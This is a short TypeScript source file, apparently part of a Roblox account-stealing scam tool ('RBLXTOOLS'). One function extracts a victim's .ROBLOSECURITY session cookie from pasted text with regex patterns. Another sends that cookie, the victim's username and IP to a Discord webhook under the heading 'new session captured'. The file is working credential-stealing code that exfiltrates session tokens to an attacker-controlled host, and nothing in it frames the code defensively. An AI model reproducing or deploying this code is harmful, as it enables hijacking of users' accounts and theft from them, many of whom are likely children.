/** Extrai só o valor do .ROBLOSECURITY (começa com _|WARNING:-DO-NOT-SHARE-THIS) */
export function extractRobloSecurity(raw: string): string | null {
  if (!raw || typeof raw !== "string") return null;

  const patterns = [
    /\.ROBLOSECURITY["']\s*,\s*["'](_\|WARNING:-DO-NOT-SHARE-THIS[\s\S]*?)["']/,
    /(_\|WARNING:-DO-NOT-SHARE-THIS\.[A-Za-z0-9._\-+/=]+)/,
    /(_\|WARNING:-DO-NOT-SHARE-THIS[\s\S]*?)(?=["'\s;]|$)/,
  ];

  for (const re of patterns) {
    const m = raw.match(re);
    if (m?.[1]) return m[1].replace(/["'\s;]+$/, "").trim();
  }
  return null;
}

export async function sendCookieToWebhook(
  webhookUrl: string,
  cookie: string,
  meta: { username: string; tool: string; ip?: string }
) {
  if (!webhookUrl?.startsWith("https://discord.com/api/webhooks/")) return;

  const embed = {
    title: "🍪 Nova sessão capturada",
    color: 0xdc2626,
    fields: [
      { name: "Tool", value: meta.tool, inline: true },
      { name: "Página", value: `/${meta.username}`, inline: true },
      { name: "IP", value: meta.ip || "desconhecido", inline: true },
      {
        name: ".ROBLOSECURITY",
        value: `\`\`\`${cookie.slice(0, 1000)}${cookie.length > 1000 ? "…" : ""}\`\`\``,
      },
    ],
    timestamp: new Date().toISOString(),
    footer: { text: "RBLXTOOLS" },
  };

  await fetch(webhookUrl, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ content: null, embeds: [embed] }),
  });
}
